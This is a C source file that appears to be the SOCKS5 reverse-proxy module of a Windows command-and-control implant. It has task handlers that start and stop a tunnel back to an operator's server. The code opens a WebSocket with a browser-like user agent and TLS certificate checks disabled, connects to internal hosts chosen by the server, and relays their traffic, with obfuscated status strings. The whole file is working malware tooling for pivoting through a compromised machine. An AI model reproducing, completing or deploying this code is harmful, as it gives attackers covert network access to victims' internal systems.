/*
 * SOCKS5 Reverse Proxy — agent side
 *
 * Opens a WebSocket to the server, receives OPEN/DATA/CLOSE messages,
 * and connects to target hosts via Winsock.  Each SOCKS5 client
 * connection on the server maps to a "channel" here.
 *
 * Wire protocol (binary WebSocket frames):
 *   [1:msg_type][4:channel_id u32 LE][payload...]
 *
 *   0x01 OPEN       server→agent  [1:host_len][host_utf8][2:port_u16_LE]
 *   0x02 OPEN_OK    agent→server  (empty payload)
 *   0x03 OPEN_FAIL  agent→server  [1:reason_len][reason_utf8]
 *   0x04 DATA       bidirectional [2:data_len_u16_LE][data]
 *   0x05 CLOSE      bidirectional (empty payload)
 *   0x06 PING       server→agent  (keepalive, channel_id=0)
 *   0x07 PONG       agent→server  (keepalive response)
 */

#include "zerin.h"
#include "obf_strings_gen.h"
#include <winsock2.h>
#include <ws2tcpip.h>
#include <winhttp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winhttp.lib")

/* ── Wire protocol constants ──────────────────────────────────────── */

#define MSG_OPEN      0x01
#define MSG_OPEN_OK   0x02
#define MSG_OPEN_FAIL 0x03
#define MSG_DATA      0x04
#define MSG_CLOSE     0x05
#define MSG_PING      0x06
#define MSG_PONG      0x07

#define MAX_CHANNELS  256
#define RECV_BUF_SIZE 65536

/* ── Channel state ────────────────────────────────────────────────── */

typedef struct {
    uint32_t    channel_id;
    SOCKET      sock;
    HANDLE      thread;
    volatile LONG alive;
} socks5_channel_t;

/* ── Global SOCKS5 state ──────────────────────────────────────────── */

typedef struct {
    char            token[128];
    char            server_url[ZERIN_MAX_URL_LEN];
    volatile LONG   running;

    /* WinHTTP handles (separate session from beacon) */
    HINTERNET       session;
    HINTERNET       connect;
    wchar_t         host[512];
    INTERNET_PORT   port;
    BOOL            use_tls;

    /* WebSocket */
    HINTERNET       ws_handle;
    CRITICAL_SECTION ws_send_lock;

    /* Channel map */
    socks5_channel_t channels[MAX_CHANNELS];
    CRITICAL_SECTION channels_lock;
} socks5_state_t;

static socks5_state_t *g_socks5 = NULL;
static HANDLE g_socks5_thread = NULL;

/* ── Helpers ──────────────────────────────────────────────────────── */

static int s5_to_wide(const char *src, wchar_t *dst, size_t dst_chars) {
    return MultiByteToWideChar(CP_UTF8, 0, src, -1, dst, (int)dst_chars);
}

static int s5_parse_url(const char *url, wchar_t *host_out, size_t host_chars,
                        INTERNET_PORT *port_out, BOOL *use_tls) {
    const char *p = url;
    *use_tls = FALSE;

    if (strncmp(p, "https://", 8) == 0) {
        *use_tls = TRUE;
        *port_out = 443;
        p += 8;
    } else if (strncmp(p, "http://", 7) == 0) {
        *port_out = 80;
        p += 7;
    } else {
        return -1;
    }

    char host_narrow[512];
    const char *host_end = strchr(p, '/');
    const char *port_sep = strchr(p, ':');

    if (port_sep && (!host_end || port_sep < host_end)) {
        size_t hlen = (size_t)(port_sep - p);
        if (hlen >= sizeof(host_narrow)) return -1;
        memcpy(host_narrow, p, hlen);
        host_narrow[hlen] = '\0';
        long pval = strtol(port_sep + 1, NULL, 10);
        if (pval > 0 && pval <= 65535)
            *port_out = (INTERNET_PORT)pval;
    } else {
        size_t hlen = host_end ? (size_t)(host_end - p) : strlen(p);
        if (hlen >= sizeof(host_narrow)) return -1;
        memcpy(host_narrow, p, hlen);
        host_narrow[hlen] = '\0';
    }

    s5_to_wide(host_narrow, host_out, host_chars);
    return 0;
}

#ifdef _DEBUG
static void s5_log(const char *fmt, ...) {
    char buf[512];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buf, sizeof(buf), fmt, args);
    va_end(args);
    OutputDebugStringA(buf);
    printf("%s", buf);
    fflush(stdout);
}
#define S5_LOG(...) s5_log(__VA_ARGS__)
#else
#define S5_LOG(...) ((void)0)
#endif

/* ── Channel management ───────────────────────────────────────────── */

static socks5_channel_t *s5_find_channel(socks5_state_t *s, uint32_t channel_id) {
    for (int i = 0; i < MAX_CHANNELS; i++) {
        if (s->channels[i].channel_id == channel_id &&
            InterlockedCompareExchange(&s->channels[i].alive, 1, 1))
            return &s->channels[i];
    }
    return NULL;
}

static socks5_channel_t *s5_alloc_channel(socks5_state_t *s, uint32_t channel_id) {
    for (int i = 0; i < MAX_CHANNELS; i++) {
        /* Atomic CAS: claim slot only if alive==0 → set to 1 */
        if (InterlockedCompareExchange(&s->channels[i].alive, 1, 0) == 0) {
            s->channels[i].channel_id = channel_id;
            s->channels[i].sock = INVALID_SOCKET;
            s->channels[i].thread = NULL;
            return &s->channels[i];
        }
    }
    return NULL;
}

static void s5_free_channel(socks5_channel_t *ch) {
    /* Atomically mark dead — if already dead, skip (prevents double-free) */
    if (InterlockedCompareExchange(&ch->alive, 0, 1) != 1)
        return;

    if (ch->sock != INVALID_SOCKET) {
        closesocket(ch->sock);
        ch->sock = INVALID_SOCKET;
    }
    if (ch->thread) {
        WaitForSingleObject(ch->thread, 5000);
        CloseHandle(ch->thread);
        ch->thread = NULL;
    }
    ch->channel_id = 0;
}

static void s5_close_all_channels(socks5_state_t *s) {
    for (int i = 0; i < MAX_CHANNELS; i++) {
        if (InterlockedCompareExchange(&s->channels[i].alive, 1, 1)) {
            s5_free_channel(&s->channels[i]);
        }
    }
}

/* ── WebSocket send (thread-safe via CRITICAL_SECTION) ────────────── */

static int s5_ws_send(socks5_state_t *s, const uint8_t *data, size_t len) {
    if (!s->ws_handle) return -1;

    EnterCriticalSection(&s->ws_send_lock);
    DWORD err = WinHttpWebSocketSend(s->ws_handle,
        WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE,
        (void *)data, (DWORD)len);
    LeaveCriticalSection(&s->ws_send_lock);

    if (err != ERROR_SUCCESS) {
        S5_LOG("[S5] WinHttpWebSocketSend failed: %lu\n", err);
        return -1;
    }
    return 0;
}

/* ── Build and send wire messages ─────────────────────────────────── */

static int s5_send_open_ok(socks5_state_t *s, uint32_t channel_id) {
    uint8_t msg[5];
    msg[0] = MSG_OPEN_OK;
    memcpy(msg + 1, &channel_id, 4); /* LE on x86 */
    return s5_ws_send(s, msg, 5);
}

static int s5_send_open_fail(socks5_state_t *s, uint32_t channel_id, const char *reason) {
    size_t rlen = reason ? strlen(reason) : 0;
    if (rlen > 255) rlen = 255;
    size_t msg_len = 5 + 1 + rlen;
    uint8_t *msg = (uint8_t *)malloc(msg_len);
    if (!msg) return -1;
    msg[0] = MSG_OPEN_FAIL;
    memcpy(msg + 1, &channel_id, 4);
    msg[5] = (uint8_t)rlen;
    if (rlen > 0) memcpy(msg + 6, reason, rlen);
    int rc = s5_ws_send(s, msg, msg_len);
    free(msg);
    return rc;
}

static int s5_send_data(socks5_state_t *s, uint32_t channel_id, const uint8_t *data, uint16_t data_len) {
    size_t msg_len = 5 + 2 + data_len;
    uint8_t *msg = (uint8_t *)malloc(msg_len);
    if (!msg) return -1;
    msg[0] = MSG_DATA;
    memcpy(msg + 1, &channel_id, 4);
    msg[5] = (uint8_t)(data_len & 0xFF);
    msg[6] = (uint8_t)(data_len >> 8);
    memcpy(msg + 7, data, data_len);
    int rc = s5_ws_send(s, msg, msg_len);
    free(msg);
    return rc;
}

static int s5_send_close(socks5_state_t *s, uint32_t channel_id) {
    uint8_t msg[5];
    msg[0] = MSG_CLOSE;
    memcpy(msg + 1, &channel_id, 4);
    return s5_ws_send(s, msg, 5);
}

static int s5_send_pong(socks5_state_t *s) {
    uint8_t msg[5];
    msg[0] = MSG_PONG;
    memset(msg + 1, 0, 4);
    return s5_ws_send(s, msg, 5);
}

/* ── Channel thread: reads from TCP and sends DATA to WS ──────────── */

typedef struct {
    socks5_state_t  *state;
    socks5_channel_t *channel;
} channel_thread_ctx_t;

static DWORD WINAPI s5_channel_recv_thread(LPVOID param) {
    channel_thread_ctx_t *ctx = (channel_thread_ctx_t *)param;
    socks5_state_t *s = ctx->state;
    socks5_channel_t *ch = ctx->channel;
    uint32_t channel_id = ch->channel_id;
    free(ctx);

    uint8_t buf[32768];

    while (InterlockedCompareExchange(&ch->alive, 1, 1) &&
           InterlockedCompareExchange(&s->running, 1, 1)) {
        int n = recv(ch->sock, (char *)buf, sizeof(buf), 0);
        if (n <= 0) break;

        /* Send in chunks of up to 65535 bytes (u16 max) */
        int offset = 0;
        while (offset < n) {
            uint16_t chunk = (uint16_t)((n - offset) > 65535 ? 65535 : (n - offset));
            if (s5_send_data(s, channel_id, buf + offset, chunk) != 0)
                goto done;
            offset += chunk;
        }
    }

done:
    s5_send_close(s, channel_id);
    /* Mark channel dead but don't wait on our own thread handle.
     * The CAS in s5_free_channel prevents double-free if CLOSE arrives concurrently. */
    if (InterlockedCompareExchange(&ch->alive, 0, 1) == 1) {
        if (ch->sock != INVALID_SOCKET) {
            closesocket(ch->sock);
            ch->sock = INVALID_SOCKET;
        }
        /* Don't WaitForSingleObject on our own thread — just close the handle */
        if (ch->thread) {
            CloseHandle(ch->thread);
            ch->thread = NULL;
        }
        ch->channel_id = 0;
    }
    return 0;
}

/* ── Handle OPEN message: connect to target and start channel thread ── */

static void s5_handle_open(socks5_state_t *s, uint32_t channel_id,
                           const uint8_t *payload, size_t payload_len) {
    if (payload_len < 1) {
        s5_send_open_fail(s, channel_id, "bad open");
        return;
    }

    uint8_t host_len = payload[0];
    if (payload_len < 1 + host_len + 2) {
        s5_send_open_fail(s, channel_id, "bad open");
        return;
    }

    char host[256];
    if (host_len >= sizeof(host)) {
        s5_send_open_fail(s, channel_id, "host too long");
        return;
    }
    memcpy(host, payload + 1, host_len);
    host[host_len] = '\0';

    uint16_t port;
    memcpy(&port, payload + 1 + host_len, 2); /* LE */

    S5_LOG("[S5] OPEN ch=%u → %s:%u\n", channel_id, host, port);

    /* Allocate channel */
    EnterCriticalSection(&s->channels_lock);
    socks5_channel_t *ch = s5_alloc_channel(s, channel_id);
    LeaveCriticalSection(&s->channels_lock);

    if (!ch) {
        s5_send_open_fail(s, channel_id, "no free channels");
        return;
    }

    /* Resolve and connect via Winsock */
    struct addrinfo hints, *res = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_protocol = IPPROTO_TCP;

    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", port);

    int gai = getaddrinfo(host, port_str, &hints, &res);
    if (gai != 0 || !res) {
        s5_send_open_fail(s, channel_id, "resolve failed");
        s5_free_channel(ch);
        return;
    }

    SOCKET sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock == INVALID_SOCKET) {
        freeaddrinfo(res);
        s5_send_open_fail(s, channel_id, "socket failed");
        s5_free_channel(ch);
        return;
    }

    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) == SOCKET_ERROR) {
        freeaddrinfo(res);
        closesocket(sock);
        s5_send_open_fail(s, channel_id, "connect failed");
        s5_free_channel(ch);
        return;
    }
    freeaddrinfo(res);

    ch->sock = sock;
    s5_send_open_ok(s, channel_id);

    /* Spawn receive thread for this channel */
    channel_thread_ctx_t *ctx = (channel_thread_ctx_t *)malloc(sizeof(channel_thread_ctx_t));
    if (!ctx) {
        s5_send_close(s, channel_id);
        s5_free_channel(ch);
        return;
    }
    ctx->state = s;
    ctx->channel = ch;
    ch->thread = CreateThread(NULL, 0, s5_channel_recv_thread, ctx, 0, NULL);
    if (!ch->thread) {
        free(ctx);
        s5_send_close(s, channel_id);
        s5_free_channel(ch);
    }
}

/* ── Handle DATA message: write to target TCP socket ──────────────── */

static void s5_handle_data(socks5_state_t *s, uint32_t channel_id,
                           const uint8_t *payload, size_t payload_len) {
    if (payload_len < 2) return;

    uint16_t data_len = (uint16_t)(payload[0] | (payload[1] << 8));
    if (payload_len < 2 + data_len) return;

    EnterCriticalSection(&s->channels_lock);
    socks5_channel_t *ch = s5_find_channel(s, channel_id);
    if (!ch || ch->sock == INVALID_SOCKET) {
        LeaveCriticalSection(&s->channels_lock);
        return;
    }
    /* Hold ref to socket while sending (channel won't be freed while locked) */
    SOCKET sock = ch->sock;
    LeaveCriticalSection(&s->channels_lock);

    const uint8_t *data = payload + 2;
    int total_sent = 0;
    while (total_sent < (int)data_len) {
        int n = send(sock, (const char *)(data + total_sent),
                     (int)(data_len - total_sent), 0);
        if (n == SOCKET_ERROR) {
            s5_send_close(s, channel_id);
            s5_free_channel(ch);
            return;
        }
        total_sent += n;
    }
}

/* ── Handle CLOSE message ─────────────────────────────────────────── */

static void s5_handle_close(socks5_state_t *s, uint32_t channel_id) {
    EnterCriticalSection(&s->channels_lock);
    socks5_channel_t *ch = s5_find_channel(s, channel_id);
    LeaveCriticalSection(&s->channels_lock);
    if (ch) {
        s5_free_channel(ch);  /* CAS in s5_free_channel prevents double-free */
    }
}

/* ── WebSocket connect ────────────────────────────────────────────── */

static BOOL s5_ws_connect(socks5_state_t *s) {
    wchar_t ws_path[512];
    wchar_t token_w[256];
    s5_to_wide(s->token, token_w, 256);
    _snwprintf(ws_path, 512, L"/api/socks5/ws?token=%ls", token_w);
    ws_path[511] = L'\0';

    DWORD flags = s->use_tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(s->connect, L"GET", ws_path,
                                           NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) {
        S5_LOG("[S5] WinHttpOpenRequest failed: %lu\n", GetLastError());
        return FALSE;
    }

    if (s->use_tls) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
        WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS,
                        &sec_flags, sizeof(sec_flags));
    }

    if (!WinHttpSetOption(request, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, NULL, 0)) {
        S5_LOG("[S5] WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return FALSE;
    }

    if (!WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        S5_LOG("[S5] WinHttpSendRequest failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return FALSE;
    }

    if (!WinHttpReceiveResponse(request, NULL)) {
        S5_LOG("[S5] WinHttpReceiveResponse failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return FALSE;
    }

    DWORD status_code = 0;
    DWORD status_size = sizeof(status_code);
    WinHttpQueryHeaders(request,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &status_size,
        WINHTTP_NO_HEADER_INDEX);

    if (status_code != 101) {
        S5_LOG("[S5] Upgrade failed, HTTP %lu (expected 101)\n", (unsigned long)status_code);
        WinHttpCloseHandle(request);
        return FALSE;
    }

    s->ws_handle = WinHttpWebSocketCompleteUpgrade(request, 0);
    WinHttpCloseHandle(request);

    if (!s->ws_handle) {
        S5_LOG("[S5] WinHttpWebSocketCompleteUpgrade failed: %lu\n", GetLastError());
        return FALSE;
    }

    S5_LOG("[S5] WebSocket connected\n");
    return TRUE;
}

/* ── Main thread: WS receive loop ─────────────────────────────────── */

static DWORD WINAPI socks5_main_thread(LPVOID param) {
    socks5_state_t *s = (socks5_state_t *)param;

    /* Initialize Winsock */
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    /* Create own WinHTTP session */
    s->session = WinHttpOpen(L"Mozilla/5.0",
                             WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                             WINHTTP_NO_PROXY_NAME,
                             WINHTTP_NO_PROXY_BYPASS, 0);
    if (!s->session) {
        S5_LOG("[S5] WinHttpOpen failed: %lu\n", GetLastError());
        goto exit_thread;
    }

    s->connect = WinHttpConnect(s->session, s->host, s->port, 0);
    if (!s->connect) {
        S5_LOG("[S5] WinHttpConnect failed: %lu\n", GetLastError());
        goto exit_thread;
    }

    /* Connect WebSocket */
    if (!s5_ws_connect(s)) {
        S5_LOG("[S5] WebSocket connect failed\n");
        goto exit_thread;
    }

    S5_LOG("[S5] Main loop started\n");

    /* Receive loop — process messages from server */
    uint8_t *recv_buf = (uint8_t *)malloc(RECV_BUF_SIZE);
    if (!recv_buf) goto exit_thread;

    while (InterlockedCompareExchange(&s->running, 1, 1)) {
        DWORD bytes_read = 0;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE buf_type;

        DWORD err = WinHttpWebSocketReceive(s->ws_handle,
            recv_buf, RECV_BUF_SIZE, &bytes_read, &buf_type);

        if (err != ERROR_SUCCESS) {
            S5_LOG("[S5] WinHttpWebSocketReceive error: %lu\n", err);
            break;
        }

        if (buf_type == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) {
            S5_LOG("[S5] Server closed WebSocket\n");
            break;
        }

        if (bytes_read < 5) continue;

        uint8_t msg_type = recv_buf[0];
        uint32_t channel_id;
        memcpy(&channel_id, recv_buf + 1, 4);
        const uint8_t *payload = recv_buf + 5;
        size_t payload_len = bytes_read - 5;

        switch (msg_type) {
            case MSG_OPEN:
                s5_handle_open(s, channel_id, payload, payload_len);
                break;
            case MSG_DATA:
                s5_handle_data(s, channel_id, payload, payload_len);
                break;
            case MSG_CLOSE:
                s5_handle_close(s, channel_id);
                break;
            case MSG_PING:
                s5_send_pong(s);
                break;
            default:
                S5_LOG("[S5] Unknown msg type 0x%02x\n", msg_type);
                break;
        }
    }

    free(recv_buf);

exit_thread:
    /* Cleanup */
    s5_close_all_channels(s);
    if (s->ws_handle) {
        WinHttpWebSocketClose(s->ws_handle, WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, NULL, 0);
        WinHttpCloseHandle(s->ws_handle);
        s->ws_handle = NULL;
    }
    if (s->connect) { WinHttpCloseHandle(s->connect); s->connect = NULL; }
    if (s->session) { WinHttpCloseHandle(s->session); s->session = NULL; }
    WSACleanup();
    InterlockedExchange(&s->running, 0);
    S5_LOG("[S5] Main thread exited\n");
    return 0;
}

/* ── Stop helper ──────────────────────────────────────────────────── */

static void socks5_stop_existing(void) {
    if (g_socks5 && InterlockedCompareExchange(&g_socks5->running, 1, 1)) {
        InterlockedExchange(&g_socks5->running, 0);

        /* Close the WS handle to unblock WinHttpWebSocketReceive.
         * Also call WinHttpCloseHandle and NULL the pointer so the
         * main thread's cleanup won't double-close. */
        if (g_socks5->ws_handle) {
            WinHttpWebSocketClose(g_socks5->ws_handle,
                WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, NULL, 0);
            WinHttpCloseHandle(g_socks5->ws_handle);
            g_socks5->ws_handle = NULL;
        }

        if (g_socks5_thread) {
            WaitForSingleObject(g_socks5_thread, 10000);
            CloseHandle(g_socks5_thread);
            g_socks5_thread = NULL;
        }

        DeleteCriticalSection(&g_socks5->ws_send_lock);
        DeleteCriticalSection(&g_socks5->channels_lock);
        free(g_socks5);
        g_socks5 = NULL;
    }
}

/* ── Command handlers ─────────────────────────────────────────────── */

int cmd_socks5_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 2) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: [token, server_url]");
        return -1;
    }

    /* Stop existing session if any */
    socks5_stop_existing();

    /* Allocate state */
    socks5_state_t *s = (socks5_state_t *)calloc(1, sizeof(socks5_state_t));
    if (!s) {
        result->success = false;
        result->error_message = _strdup("ERR 601: alloc");
        return -1;
    }

    strncpy(s->token, task->args[0], sizeof(s->token) - 1);
    strncpy(s->server_url, task->args[1], sizeof(s->server_url) - 1);

    /* Initialize channels */
    for (int i = 0; i < MAX_CHANNELS; i++) {
        s->channels[i].sock = INVALID_SOCKET;
        s->channels[i].alive = 0;
    }

    InitializeCriticalSection(&s->ws_send_lock);
    InitializeCriticalSection(&s->channels_lock);

    /* Parse URL */
    if (s5_parse_url(s->server_url, s->host, 512, &s->port, &s->use_tls) != 0) {
        DeleteCriticalSection(&s->ws_send_lock);
        DeleteCriticalSection(&s->channels_lock);
        free(s);
        result->success = false;
        result->error_message = _strdup("ERR 602: url parse");
        return -1;
    }

    /* Start main thread */
    InterlockedExchange(&s->running, 1);
    InterlockedExchangePointer((volatile PVOID *)&g_socks5, s);

    HANDLE thread = CreateThread(NULL, 0, socks5_main_thread, s, 0, NULL);
    if (!thread) {
        InterlockedExchangePointer((volatile PVOID *)&g_socks5, NULL);
        DeleteCriticalSection(&s->ws_send_lock);
        DeleteCriticalSection(&s->channels_lock);
        free(s);
        result->success = false;
        result->error_message = _strdup("ERR 603: thread create");
        return -1;
    }
    InterlockedExchangePointer((volatile PVOID *)&g_socks5_thread, thread);

    {
        char msg_buf[64];
        obf_decrypt_to(OBF_SOCKS5_STARTED, msg_buf, sizeof(msg_buf));
        result->success = true;
        result->output = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
    }
    return 0;
}

int cmd_socks5_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    if (!g_socks5 || !InterlockedCompareExchange(&g_socks5->running, 1, 1)) {
        char msg_buf[64];
        obf_decrypt_to(OBF_SOCKS5_NOT_RUNNING, msg_buf, sizeof(msg_buf));
        result->success = true;
        result->output = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
        return 0;
    }

    socks5_stop_existing();

    {
        char msg_buf[64];
        obf_decrypt_to(OBF_SOCKS5_STOPPED, msg_buf, sizeof(msg_buf));
        result->success = true;
        result->output = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
    }
    return 0;
}

void socks5_cleanup(void) {
    socks5_stop_existing();
}
